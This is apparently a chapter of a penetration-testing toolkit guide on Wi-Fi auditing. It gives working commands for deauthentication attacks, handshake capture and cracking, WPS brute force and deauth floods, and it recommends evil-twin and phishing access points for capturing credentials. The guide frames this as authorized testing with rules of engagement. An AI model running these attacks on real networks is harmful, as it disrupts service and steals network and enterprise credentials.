# 18. Wireless

Wi-Fi auditing: discovery, deauth, WPA handshakes, WPS, evil twins.
Installed by `install.sh` category `wireless`. ⚠ WSL: needs USB adapter passthrough (`usbipd-win`) + monitor-mode-capable hardware.

## Core tools

### Aircrack-ng suite `[CORE]`
The foundation: monitor mode, capture, injection, cracking.

| Binary | Role |
|---|---|
| `airmon-ng` | enable monitor mode (`airmon-ng start wlan0`) |
| `airodump-ng` | discover networks/clients, capture handshakes |
| `aireplay-ng` | deauth & injection attacks |
| `aircrack-ng` | crack captured WPA handshakes |
| `airbase-ng` | rogue AP creation |

```bash
airmon-ng check kill && airmon-ng start wlan0
airodump-ng wlan0mon                                   # survey
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon
aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF wlan0mon   # force reconnect → handshake
aircrack-ng -w rockyou.txt cap-01.cap
```
*Install:* apt `aircrack-ng`.

### Wifite2 `[CORE]`
Automated wrapper over the aircrack stack + PMKID + WPS attacks. One command, all networks.

```bash
sudo wifite2
sudo wifite2 --wpa --dict rockyou.txt --kill-conflicts
```
*Install:* clone → `wifite2` launcher.

### Kismet `[CORE]`
Passive wireless sniffer/detector: Wi-Fi, BLE, Zigbee, SDR — no transmission, maps the RF environment.

```bash
kismet    # web UI on http://localhost:2501
```
*Install:* apt `kismet` where available (clone for full build).

## Situational / niche

| Tool | Purpose | Notes |
|---|---|---|
| **Reaver** | WPS PIN brute force | `reaver -i wlan0mon -b AA:BB:... -vv` |
| **Bully** | WPS brute force (often more reliable) | `bully -b AA:BB:... -c 6 wlan0mon` |
| **pixiewps** | Offline WPS PIN computation | pixie-dust on captured nonces — instant when vulnerable |
| **mdk3 / mdk4** | Deauth floods, beacon spam, auth DoS | `mdk4 wlan0mon d -t AA:BB:...` |
| **airgeddon** | All-in-one wireless attack framework | menu-driven, great for learning |
| **Fluxion** | Evil-twin AP attacks | clone + deauth → fake portal |
| **Wifiphisher** | Rogue AP + phishing | automated evil twin with phishing templates |
| **hostapd-wpe** | Rogue AP for WPA-EAP credential capture | enterprise (802.1X) networks |
| **EAPHammer** | Targeted WPA2-EAP attacks | evil twin + NTLM capture from enterprise clients |
| **bettercap (wifi)** | Deauth + PMKID capture | `wifi.recon on; wifi.deauth AA:BB:...; wifi.handshakes` |

## Decision tree

```
Target network is…
├── WPA2 personal → Wifite2 (tries PMKID → handshake → crack)
│                    aircrack stack for manual control
├── WPS enabled   → Reaver/Bully/pixiewps first (minutes vs hours)
├── WPA2-Enterprise (EAP) → hostapd-wpe / EAPHammer evil twin
└── Captive portal / guest → Wifiphisher phishing page
```

## Rules of engagement for wireless

1. Confirm the written authorization explicitly covers RF testing.
2. Avoid deauth against networks that aren't in scope (hospitals, neighbors).
3. Capture handshakes rather than brute-deauthing for hours.
4. Report rogue-AP findings with detection guidance for the blue team.
